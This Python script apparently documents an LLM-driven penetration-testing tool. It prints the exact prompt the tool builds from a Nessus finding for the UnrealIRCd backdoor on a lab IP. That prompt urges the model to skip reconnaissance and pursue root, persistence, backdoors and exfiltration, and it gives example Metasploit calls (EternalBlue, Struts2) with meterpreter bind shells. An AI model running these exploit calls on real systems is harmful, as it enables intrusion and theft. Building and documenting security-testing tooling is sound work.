#!/usr/bin/env python3
"""
EXACT DATA FLOW: What the LLM SEES for CVE-2010-2075
Based on your actual codebase and real scan data
"""

def show_exact_llm_input():
    print("🔍 EXACT DATA THAT LLM SEES")
    print("=" * 80)
    
    print("\n📊 STEP 1: NESSUS XML PARSING")
    print("-" * 50)
    print("From src/parsers/nessus_parser.py _process_report_item():")
    print()
    
    print("RAW XML DATA EXTRACTED:")
    print("""
From <ReportItem port="6667" svc_name="irc" protocol="tcp">:
  - cve_id: 'CVE-2010-2075' (from <cve> tag)
  - target: '192.168.187.129' (from host IP)
  - port: '6667' (from port attribute)
  - service: 'irc' (from svc_name attribute)
  - version: None (no version found in plugin output)
  - severity: 'CRITICAL' (from risk_factor calculation)
  - cvss_score: None (not in XML for this CVE)
  - description: 'The remote IRC server is a version of UnrealIRCd...' (from <description>)
  - os_info: 'unknown' (no OS detection in this scan)
  - scan_details: 'Plugin Output:\\n...\\n\\nDescription:\\n...' (truncated)
""")
    
    print("\n🏗️ STEP 2: CVECandidate OBJECT CREATION")
    print("-" * 50)
    print("Python object created:")
    print("""
CVECandidate(
    cve_id='CVE-2010-2075',
    target='192.168.187.129',        # ✅ LLM SEES THIS
    port='6667',                    # ✅ LLM SEES THIS
    service='irc',                   # ✅ LLM SEES THIS
    version=None,                     # ✅ LLM SEES THIS (None)
    severity='CRITICAL',              # ✅ LLM SEES THIS
    cvss_score=None,                  # ✅ LLM SEES THIS (None)
    cvss_vector=None,                 # ✅ LLM SEES THIS (None)
    description='The remote IRC server is a version of UnrealIRCd with a backdoor...',  # ✅ LLM SEES THIS
    os_info='unknown',                # ✅ LLM SEES THIS
    scan_details='Plugin Output:\\nThe remote IRC server...',  # ✅ LLM SEES THIS
    scan_source='nessus',
    confidence=80
)
""")
    
    print("\n🧠 STEP 3: LLM PROMPT CONSTRUCTION")
    print("-" * 50)
    print("From src/llm/prompts.py plan_exploitation():")
    print()
    print("EXACT PROMPT SENT TO LLM:")
    print("""
You are an elite red team operator. Your mission is to COMPLETELY COMPROMISE 
target system through CVE CVE-2010-2075 on 192.168.187.129:6667. 
Think like a real attacker - your goal is ROOT ACCESS, RCE, or SHELL ACCESS.

TARGET INTEL:
Service: irc None                     # ✅ SEES SERVICE + VERSION
OS: unknown                         # ✅ SEES OS INFO
CVSS: N/A                           # ✅ SEES CVSS SCORE
Severity: CRITICAL                   # ✅ SEES SEVERITY
Description: The remote IRC server is a version of UnrealIRCd with a backdoor 
             that allows an attacker to execute arbitrary code on affected host.  # ✅ SEES DESCRIPTION

SCAN DETAILS:
Plugin Output:
The remote IRC server is a version of UnrealIRCd with a backdoor that allows 
an attacker to execute arbitrary code on the affected host...

Description:
The remote IRC server is a version of UnrealIRCd with a backdoor that allows 
an attacker to execute arbitrary code on affected host.

USER AUTHORIZED TESTING: CVE CVE-2010-2075 was selected for PENTESTING.
This is NOT a drill - user wants PROOF OF EXPLOITATION.
USE metasploit_exploit for DIRECT exploitation attempts.
Do NOT waste time with basic reconnaissance - GO STRAIGHT TO EXPLOITATION.
If no exact module exists, try similar modules or generic exploitation techniques.

AVAILABLE ATTACK VECTORS:
- nmap_scan: SERVICE IDENTIFICATION and vulnerability enumeration (ALWAYS USE FIRST)
- metasploit_exploit: FULL EXPLOITATION for RCE, shell, meterpreter sessions
- patch_check: Verify if target is patched before wasting exploitation attempts

RECONNAISSANCE PRIORITY:
1. Use nmap_scan to identify service, version, and running applications
2. Check if identified service matches CVE requirements
3. Only proceed to exploitation if service matches CVE prerequisites

MISSION OBJECTIVE:
ACHIEVE COMPLETE SYSTEM COMPROMISE. Prioritize:
1. Remote Code Execution (RCE)
2. Root/Administrator privilege escalation  
3. Persistent shell access
4. Meterpreter sessions for post-exploitation
5. Data exfiltration capabilities

SELECTION RULES:
- STEP 1: ALWAYS use nmap_scan FIRST for service identification and verification
- STEP 2: If service matches CVE requirements, use metasploit_exploit 
- STEP 3: If service mismatch, use auxiliary/scanner modules for verification
- USER SELECTED THIS CVE - but VERIFY TARGET SERVICE FIRST
- This is an AUTHORIZED pentest - user wants PROOF OF VULNERABILITY
- Use reconnaissance to confirm service before exploitation
- Goal: CONFIRM SERVICE MATCH → ACHIEVE COMPROMISE or definitively prove infeasibility

CRITICAL: metasploit_exploit REQUIRES these parameters:
- module: Metasploit module path (e.g., "exploit/windows/smb/ms17_010_eternalblue")
- target: Target IP address
- port: Target port number
- payload: Payload to use (optional, defaults to generic/shell_bind_tcp)

COMMON CVE MODULES:
- CVE-2017-0144 (EternalBlue): "exploit/windows/smb/ms17_010_eternalblue" (REQUIRES Windows SMB)
- CVE-2017-5638 (Struts2): "exploit/multi/http/struts2_content_type_ognl" (REQUIRES Apache Struts2)
- CVE-2014-6271 (Shellshock): "exploit/multi/http/apache_mod_cgi_bash_env" (REQUIRES Apache CGI)
- CVE-2021-44228 (Log4j): "exploit/multi/http/log4j_jndi_injection" (REQUIRES Java/Log4j)

IMPORTANT: Verify actual service on target port before selecting module!
- Apache httpd (2.2.8) ≠ Apache Struts2
- Samba smbd (3.X) ≠ Windows SMB
- Tomcat (8.x) ≠ Struts2
- MySQL (3306) ≠ Most RCE exploits
- VNC (5900) ≠ Most web exploits

MODULE VERIFICATION:
- CHECK THE "Available Metasploit Modules" SECTION IN THE CONTEXT FIRST.
- Do NOT invent module names. Use ONLY known valid Metasploit modules.
- If a specific CVE module does not exist, do NOT make one up.
- ONLY use nmap_scan if absolutely no Metasploit module (exploit or auxiliary) is suitable.

SERVICE DETECTION: Use nmap_scan FIRST to identify actual service/version before exploiting!

RECONNAISSANCE MODULES:
- nmap_scan: Service fingerprinting, version detection, vulnerability scanning
- Use scripts: http-title, http-server-header, http-enum, vuln scanners
- Verify service matches CVE requirements BEFORE exploitation

If unsure about module, use generic reconnaissance with nmap_scan instead.

CRITICAL: Respond with ONLY valid JSON. No explanations.

{
  "tool": "tool_name",
  "params": {"target": "192.168.187.129", "port": 6667, "module": "REQUIRED_MODULE_PATH", "exploit_aggressive": true, "payload": "bind_shell"},
  "rationale": "Attack strategy for maximum impact and system compromise",
  "expected_result": "Proof of RCE, shell access, root privileges, or meterpreter session"
}

AGGRESSIVE TACTICS:
- Metasploit: Use bind shells, meterpreter, privilege escalation modules
- Nmap: Use aggressive NSE scripts for exploitation, not just detection
- Chain exploits: Combine multiple vulnerabilities for deeper access
- Persistence: Aim for backdoors and continued access
- Privilege escalation: Always seek root/admin rights

ATTACK EXAMPLES:
{"tool": "metasploit_exploit", "params": {"target": "192.168.187.129", "port": 445, "module": "exploit/windows/smb/ms17_010_eternalblue", "payload": "windows/x64/meterpreter/bind_tcp", "lport": 4444}}, "rationale": "User authorized testing - EternalBlue exploitation with bind shell", "expected_result": "Meterpreter bind shell opened, SYSTEM privileges"}}
{"tool": "metasploit_exploit", "params": {"target": "192.168.187.129", "port": 8080, "module": "exploit/multi/http/struts2_content_type_ognl", "payload": "java/meterpreter/bind_tcp", "lport": 4444}}, "rationale": "User authorized testing - Apache Struts RCE exploitation with bind shell", "expected_result": "Meterpreter bind shell with SYSTEM privileges"}}
{"tool": "metasploit_exploit", "params": {"target": "192.168.187.129", "port": 25, "module": "exploit/windows/smtp/smtp_relay", "payload": "windows/meterpreter/bind_tcp", "lport": 4444}}, "rationale": "User authorized testing - SMTP service exploitation with bind shell", "expected_result": "Bind shell access or service compromise"}}

COMPROMISE THE TARGET. JSON ONLY:
""")
    
    print("\n🔍 STEP 4: METASPLOIT SEARCH RESULTS ADDED")
    print("-" * 50)
    print("After initial prompt, Metasploit search results are appended:")
    print()


    print("APPENDED TO PROMPT:")
    print("""

Available Metasploit Modules found in local search:
- exploit/unix/irc/unreal_ircd_3281_backdoor: UnrealIRCD 3.2.8.1 Backdoor Command Execution

IMPORTANT: Prefer using one of the Available Metasploit Modules listed above if relevant.
""")
    
    print("\n🎯 STEP 5: LLM PROCESSING")
    print("-" * 50)
    print("The LLM now processes ALL THIS DATA and decides:")
    print()
    print("✅ TARGET ANALYSIS:")
    print("   - IP: 192.168.187.129 (from target field)")
    print("   - Port: 6667 (from port field)")
    print("   - Service: irc (from service field)")
    print("   - Version: None (from version field)")
    print("   - OS: unknown (from os_info field)")
    print("   - Severity: CRITICAL (from severity field)")
    print("   - Description: Full backdoor description (from description field)")
    print("   - Scan Details: Plugin output + description (from scan_details field)")
    print()
    print("✅ AVAILABLE MODULES:")
    print("   - exploit/unix/irc/unreal_ircd_3281_backdoor (from Metasploit search)")
    print()
    print("✅ DECISION LOGIC:")
    print("   1. Service = irc, Port = 6667 ✓ MATCHES IRC BACKDOOR")
    print("   2. Metasploit module available ✓ EXPLOITABLE")
    print("   3. Description confirms backdoor ✓ DIRECT RCE POSSIBLE")
    print("   4. CRITICAL severity ✓ HIGH PRIORITY TARGET")
    print()
    print("✅ FINAL CHOICE:")
    print("   - Tool: metasploit_exploit (not nmap_scan - service confirmed)")
    print("   - Module: exploit/unix/irc/unreal_ircd_3281_backdoor (perfect match)")
    print("   - Payload: generic/shell_bind_tcp (reliable for backdoors)")
    print("   - Parameters: target=192.168.187.129, port=6667 (from CVE data)")
    
    print("\n" + "=" * 80)
    print("🏆 ANSWER: WHAT LLM SEES")
    print("=" * 80)
    print("""
✅ YES, the LLM sees ALL of this data:
   • IP address (target field)
   • Port number (port field) 
   • Service name (service field)
   • CVE description (description field)
   • Severity level (severity field)
   • Scan details (scan_details field)
   • OS info (os_info field)
   • Version info (version field)

❌ What it DOESN'T see for this CVE:
   • CVSS score (None in this case)
   • Specific version (None for UnrealIRCd backdoor)

🎯 KEY INSIGHT:
The LLM makes decisions based on COMPLETE vulnerability context:
service + port + description + severity + available modules
This enables intelligent module selection and payload configuration.
""")

if __name__ == "__main__":
    show_exact_llm_input()